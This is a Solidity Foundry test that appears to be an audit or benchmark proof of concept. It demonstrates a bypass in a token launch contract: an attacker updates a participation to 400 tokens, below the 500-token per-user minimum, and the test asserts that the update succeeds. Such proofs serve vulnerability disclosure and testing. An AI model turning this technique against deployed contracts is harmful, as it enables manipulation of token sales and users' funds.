// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_259_L02_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal constant INIT_ID = keccak256("init");
    bytes32 internal constant NEW_ID = keccak256("new");
    bytes32 internal constant USER_ID = keccak256("attackerUser");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);

        _setupGroup();
        _fundAttacker();
        _participateInitial();
        _attackUpdate();
    }

    function _setupGroup() private {
        _setupLaunchGroup();
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true})
        );
    }

    function _fundAttacker() private {
        vm.prank(user1);
        currency.transfer(attacker, 1000 * 10 ** 18);
    }

    function _participateInitial() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: INIT_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), 500 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attackUpdate() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: INIT_ID,
            newLaunchParticipationId: NEW_ID,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 400 * 10 ** 18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);

        vm.startPrank(attacker);
        bool ok = _bypass("updateParticipation below minTokenAmountPerUser", address(launch), data);
        vm.stopPrank();

        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(NEW_ID);
        assertEq(info.tokenAmount, 400 * 10 ** 18, "token amount");
        assertLt(info.tokenAmount, 500 * 10 ** 18, "should be below min");
        assertGe(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID),
            500 * 10 ** 18,
            "accounting should remain above min"
        );
    }
}
